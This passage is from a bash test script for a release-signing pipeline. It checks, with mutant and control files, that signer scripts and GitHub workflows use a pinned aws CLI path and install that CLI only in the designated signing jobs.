  if [ -n "$(nosign "$work/nosign/m.sh")" ]; then ok "R1 mutant: bin/release-sign.sh with the line '${pair:0:40}' is found by the no-signing judge"; else bad "R1 mutant: the no-signing judge missed '$pair'"; fi
done
# no bare /usr/local/bin/aws path is left in any non-test script or workflow (the pinned aws CLI is installed
# under RUNNER_TEMP/aws-cli/aws by bin/install-scanner.sh aws-cli).
# The KA-0 guard's `--aws` defaults (found by name) in bin/chain-verify.py are not this scan's subject.
bare_aws() { grep -rIn --include='*.sh' --include='*.py' --include='*.yml' -e '/usr/local/bin/aws' "$@" 2>/dev/null | grep -v -e '-test\.' ; }
if [ -z "$(bare_aws "$root/bin" "$root/.github/workflows")" ]; then ok "KA-2 p4 group 4 no script or workflow of the repository names /usr/local/bin/aws"; else bad "KA-2 p4 group 4 a bare aws path is left: $(bare_aws "$root/bin" "$root/.github/workflows" | head -3 | tr '\n' ' ')"; fi
mkdir -p "$work/bareaws"; printf '#!/usr/bin/env bash\npython3 bin/chain-verify.py kms-sign --aws /usr/local/bin/aws --key-ref x\n' > "$work/bareaws/m.sh"
if [ -n "$(bare_aws "$work/bareaws")" ]; then ok "KA-2 p4 group 4 mutant: a script that names /usr/local/bin/aws is found by the scan"; else bad "KA-2 p4 group 4 mutant: the bare-path scan missed a script that names /usr/local/bin/aws"; fi
# every job of release.yml that reaches KMS (the two sign jobs) (its steps run bin/witness-sign-staged.sh or
# bin/with-aws-token.sh) installs the pinned aws CLI
# (bin/install-scanner.sh aws-cli, which checks aws-cli/<pinned version>) in a step BEFORE the first of those steps; the judge is proven on a mutant that loses the install step.
ssjudge() { python3 - "$1" <<'SSPY'
import sys, yaml
d = yaml.safe_load(open(sys.argv[1]))
for job, j in d["jobs"].items():
    runs = [str(s.get("run", "")) for s in j.get("steps", [])]
    first = next((i for i, r in enumerate(runs) if "witness-sign-staged.sh" in r or "with-aws-token.sh" in r), None)
    if first is None:
        continue
    inst = next((i for i, r in enumerate(runs) if r.strip() == "bash bin/install-scanner.sh aws-cli"), None)
    print("%s %s" % (job, "ok" if inst is not None and inst < first else "MISSING"))
SSPY
}
for jb in sign sign-check; do
  ssout=$(ssjudge "$root/.github/workflows/release.yml")
  if [[ $'\n'"$ssout"$'\n' == *$'\n'"$jb ok"$'\n'* ]]; then ok "KA-2 p4 group 4 release.yml job $jb installs the pinned aws CLI before its first KMS-reaching step"; else bad "KA-2 p4 group 4 release.yml job $jb has no pinned aws CLI install before its first KMS-reaching step"; fi
done
grep -v 'install-scanner.sh aws-cli' "$root/.github/workflows/release.yml" > "$work/ss_noaws.yml"
ssout=$(ssjudge "$work/ss_noaws.yml")
if [[ "$ssout" == *MISSING* ]]; then ok "KA-2 p4 group 4 mutant: a release.yml without the aws CLI install is found by the judge"; else bad "KA-2 p4 group 4 mutant: the aws CLI judge missed a file without the install"; fi
# no signer script leaves the aws CLI to be found by name. Every direct call of bin/chain-verify.py
# key-ref-check, kms-sign, sign or sign-record, and every call of bin/with-aws-token.sh kms-sign
# (the wrapper appends --aws only for sign and sign-record), carries the literal --aws "$RUNNER_TEMP/aws-cli/aws" in its (continued) line. The scan reads every non-test script of bin/.
awscalls() { python3 - "$@" <<'AWSPY'
import os, re, sys
bad = []
SUBS = r"(?:key-ref-check|kms-sign|sign-record|sign)(?![-\w])"
for pth in sys.argv[1:]:
    text = open(pth, errors="replace").read()
    # a call through a variable that the same file assigns a path ending in chain-verify.py ("$KMSSIGN") is
    # judged like a literal call; "$AWS" counts as the RUNNER_TEMP literal only where the file
    # assigns AWS exactly the pinned path ($RUNNER_TEMP/aws-cli/aws, as $RUNNER_TEMP, ${RUNNER_TEMP} or ${RUNNER_TEMP:-}, quoted or not), never a bare name
    names = re.findall(r"(?m)^\s*(?:export\s+)?([A-Za-z_]\w*)=[\"']?\S*chain-verify\.py[\"']?\s*(?:#.*)?$", text)
    aws_pinned = re.search(r"(?m)^\s*AWS=(\"?)\$\{?RUNNER_TEMP(?::-)?\}?/aws-cli/aws\1\s*(?:#.*)?$", text) is not None
    callee = r"(?:\S*chain-verify\.py" + "".join(r"|[\"']?\$\{?%s\}?[\"']?" % re.escape(n) for n in names) + r")"
    for ln in re.sub(r"\\\n\s*", " ", text).split("\n"):
        if ln.lstrip().startswith("#"):
            continue
        direct = re.search(r"\S+\s+(?:-\S+\s+)*" + callee + r"\s+" + SUBS, ln)
        if direct and re.search(callee + r"\s+key-ref-check(?![-\w])", ln) and "--algorithm-guard" not in ln:
            direct = None      # S2: the plain key-ref-check compares text and asks aws nothing; only the algorithm guard reaches the pinned aws CLI
        wrapped = re.search(r"with-aws-token\.sh\s+kms-sign(?![-\w])", ln)
        named = '--aws "$RUNNER_TEMP/aws-cli/aws"' in ln or (aws_pinned and '--aws "$AWS"' in ln)
        if (direct or wrapped) and not named:
            bad.append("%s: %s" % (os.path.basename(pth), re.sub(r"\s+", " ", ln.strip())[:110]))
print("\n".join(bad))
AWSPY
}
real_scripts=(); for f in "$root"/bin/*.sh; do case "$f" in *-test.sh) ;; *) real_scripts+=("$f") ;; esac; done
# the run: text of the workflows is scanned too (none calls kms-sign today)
for f in "$root"/.github/workflows/*.y*ml; do real_scripts+=("$f"); done
awsout=$(awscalls "${real_scripts[@]}")
if [ -z "$awsout" ]; then ok "KA-2 p4 r2 C1 every direct chain-verify.py key-ref-check/kms-sign/sign/sign-record call and every wrapped kms-sign call in bin/*.sh names --aws \"\$RUNNER_TEMP/aws-cli/aws\""; else bad "KA-2 p4 r2 C1 a signer call leaves the aws CLI to be found by name: $(head -3 <<< "$awsout" | tr '\n' ' ')"; fi
mkdir -p "$work/awscalls"
printf '#!/usr/bin/env bash\npython3 -I -B bin/chain-verify.py kms-sign --key-ref x --digest y\n' > "$work/awscalls/m_kms.sh"
printf '#!/usr/bin/env bash\npython3 -I -B bin/chain-verify.py key-ref-check --algorithm-guard\n' > "$work/awscalls/m_keyref.sh"
printf '#!/usr/bin/env bash\nbash bin/with-aws-token.sh kms-sign --key-ref x \\\n  --digest y --out z\n' > "$work/awscalls/m_wrapped.sh"
printf '#!/usr/bin/env bash\npython3 -I -B bin/chain-verify.py sign-record --payload p --out o\n' > "$work/awscalls/m_record.sh"
for m in m_kms m_keyref m_wrapped m_record; do
  if [ -n "$(awscalls "$work/awscalls/$m.sh")" ]; then ok "KA-2 p4 r2 C1 mutant: $m (a signer call with no --aws) is found by the scan"; else bad "KA-2 p4 r2 C1 mutant: the aws scan missed $m"; fi
done
# the variable call and the "$AWS" spelling
python3 - "$root/bin/release-signatures.sh" "$work/awscalls/m_sigs_noaws.sh" <<'C3PY'
import re, sys
src = open(sys.argv[1]).read()
open(sys.argv[2], "w").write(src.replace(' --aws "$RUNNER_TEMP/aws-cli/aws"', ""))                 # every wrapped kms-sign call of Sign's release step with --aws dropped
C3PY
if cmp -s "$root/bin/release-signatures.sh" "$work/awscalls/m_sigs_noaws.sh"; then bad "KA-2 p4 r2 C3 mutant: the --aws dropped mutation did not apply"; elif [ -n "$(awscalls "$work/awscalls/m_sigs_noaws.sh")" ]; then ok "KA-2 p4 r2 C3 mutant: the real release-signatures.sh with --aws dropped from its wrapped kms-sign calls is found by the scan"; else bad "KA-2 p4 r2 C3 mutant: the aws scan missed release-signatures.sh without --aws on its kms-sign calls"; fi
printf 'jobs:\n  j:\n    steps:\n      - run: |\n          python3 -I -B bin/chain-verify.py kms-sign --key-ref x \\\n            --digest y\n' > "$work/awscalls/m_wf.yml"
if [ -n "$(awscalls "$work/awscalls/m_wf.yml")" ]; then ok "KA-2 p4 r2 C3 mutant: a workflow run: text calling kms-sign with no --aws is found by the scan"; else bad "KA-2 p4 r2 C3 mutant: the aws scan missed a workflow run: text calling kms-sign with no --aws"; fi
printf '#!/usr/bin/env bash\nbash bin/with-aws-token.sh sign --check --out o\npython3 -I -B bin/chain-verify.py key-ref-check --algorithm-guard --aws "$RUNNER_TEMP/aws-cli/aws"\n' > "$work/awscalls/c_ok.sh"
if [ -z "$(awscalls "$work/awscalls/c_ok.sh")" ]; then ok "KA-2 p4 r2 C1 control: the wrapper's sign (it appends --aws itself) and a key-ref-check with the literal --aws are not flagged"; else bad "KA-2 p4 r2 C1 control: the aws scan flags a call that is fine"; fi
printf '#!/usr/bin/env bash\npython3 -I -B bin/chain-verify.py key-ref-check\n' > "$work/awscalls/c_keyref.sh"
if [ -z "$(awscalls "$work/awscalls/c_keyref.sh")" ]; then ok "KA-2 p4 r2 C1 control (S2): the plain key-ref-check (no algorithm guard, no aws) is not flagged"; else bad "KA-2 p4 r2 C1 control (S2): the aws scan flags a plain key-ref-check"; fi
# the pinned aws CLI is installed only where KMS is reached: `bash bin/install-scanner.sh aws-cli` runs in no
# job of .github/workflows/*.yml except the sign jobs of release.yml (sign and sign-check, REQ-REL-017-AC11) (S2, R1: the Release job reaches no KMS key and
# installs no aws CLI)
# .yml and .yaml, workflows and composite actions
awsfiles() {
  local r=$1; shopt -s globstar nullglob
  printf '%s\n' "$r"/.github/workflows/*.y*ml "$r"/.github/actions/**/action.y*ml
}
awsjobs() { python3 - "$@" <<'JOBSPY'
import os, re, sys, yaml
INST = re.compile(r"install-scanner\.sh\s+[\"']?aws-cli[\"']?(?![-\w])")      # bare or quoted
for pth in sys.argv[1:]:
    d = yaml.safe_load(open(pth)) or {}
    jobs = dict(d.get("jobs") or {})
    if isinstance(d.get("runs"), dict):
        jobs["(action)"] = {"steps": d["runs"].get("steps")}
    for job, j in jobs.items():
        if any(INST.search(str(s.get("run", ""))) for s in (j.get("steps") or [])):
            print("%s:%s" % (os.path.basename(pth), job))
JOBSPY
}
ALLOWED_AWS_JOBS=$'release.yml:sign\nrelease.yml:sign-check\nrelease.yml:sign-tag'
mapfile -t aw_files < <(awsfiles "$root"); aj=$(awsjobs "${aw_files[@]}" | sort)
if [ "$aj" = "$ALLOWED_AWS_JOBS" ]; then ok "KA-2 p4 r2 1b' R1 the aws CLI is installed in exactly the three signing jobs (release.yml sign, sign-check and sign-tag) and in no other job of any workflow, the Release job holds none"; else bad "KA-2 p4 r2 1b' the aws CLI install runs in: $(tr '\n' ' ' <<< "$aj")"; fi
mkdir -p "$work/awsjobs"; python3 - "$root/.github/workflows/release.yml" "$work/awsjobs/release.yml" <<'JOBMUT'
import sys, yaml
d = yaml.safe_load(open(sys.argv[1]))
job = next(iter(d["jobs"]))
d["jobs"][job].setdefault("steps", []).insert(0, {"name": "install the aws CLI", "run": "bash bin/install-scanner.sh aws-cli"})
yaml.safe_dump(d, open(sys.argv[2], "w"))
JOBMUT
mj=$(awsjobs "$work/awsjobs/release.yml" | grep -vxF "$ALLOWED_AWS_JOBS" || true)
if [ -n "$mj" ] && ! grep -qxF "$mj" <<< "$ALLOWED_AWS_JOBS"; then ok "KA-2 p4 r2 1b' mutant: an aws CLI install step in a job of release.yml outside the sign jobs ($mj) is outside the allowed signing jobs, so the tree-level check is red"; else bad "KA-2 p4 r2 1b' mutant: the aws CLI install in a stage-build.yml job was not found outside the allowed jobs ($mj)"; fi
# the file set is .y*ml in workflows and action.y*ml under .github/actions (a .yaml workflow, a composite
# action), and `aws-cli` is matched quoted as well as bare
mkdir -p "$work/awstree/.github/workflows" "$work/awstree/.github/actions/x/y"
printf 'jobs:\n  j:\n    steps:\n      - run: bash bin/install-scanner.sh aws-cli\n' > "$work/awstree/.github/workflows/w.yaml"
mapfile -t tf < <(awsfiles "$work/awstree"); mj=$(awsjobs "${tf[@]}")
if [ "$mj" = "w.yaml:j" ] && ! grep -qxF "$mj" <<< "$ALLOWED_AWS_JOBS"; then ok "KA-2 p4 r2 C4 mutant: an aws CLI install in a .yaml workflow ($mj) is found and is outside the allowed signing jobs"; else bad "KA-2 p4 r2 C4 mutant: the aws CLI install in a .yaml workflow was not found by the scan ($mj)"; fi
rm -f "$work/awstree/.github/workflows/w.yaml"
printf 'jobs:\n  j:\n    steps:\n      - run: bash bin/install-scanner.sh "aws-cli"\n' > "$work/awstree/.github/workflows/q.yml"
mapfile -t tf < <(awsfiles "$work/awstree"); mj=$(awsjobs "${tf[@]}")
if [ "$mj" = "q.yml:j" ] && ! grep -qxF "$mj" <<< "$ALLOWED_AWS_JOBS"; then ok "KA-2 p4 r2 C4 mutant: a quoted \"aws-cli\" install ($mj) is found and is outside the allowed signing jobs"; else bad "KA-2 p4 r2 C4 mutant: the quoted \"aws-cli\" install was not found by the scan ($mj)"; fi
# a local composite action that installs the aws CLI is found by the scan, and it is outside the allowed signing jobs
rm -f "$work/awstree/.github/workflows/q.yml"
printf 'runs:\n  using: composite\n  steps:\n    - run: bash bin/install-scanner.sh aws-cli\n      shell: bash\n' \
  > "$work/awstree/.github/actions/x/y/action.yml"
mapfile -t tf < <(awsfiles "$work/awstree"); mj=$(awsjobs "${tf[@]}")
if [ "$mj" = "action.yml:(action)" ] && ! grep -qxF "$mj" <<< "$ALLOWED_AWS_JOBS"; then
  ok "mutant: an aws CLI install in a local composite action ($mj) is found and is outside the allowed signing jobs"
else
  bad "mutant: the aws CLI install in a local composite action was not found by the scan ($mj)"
fi
echo "pass=$pass fail=$failn"
[ "$failn" = 0 ]
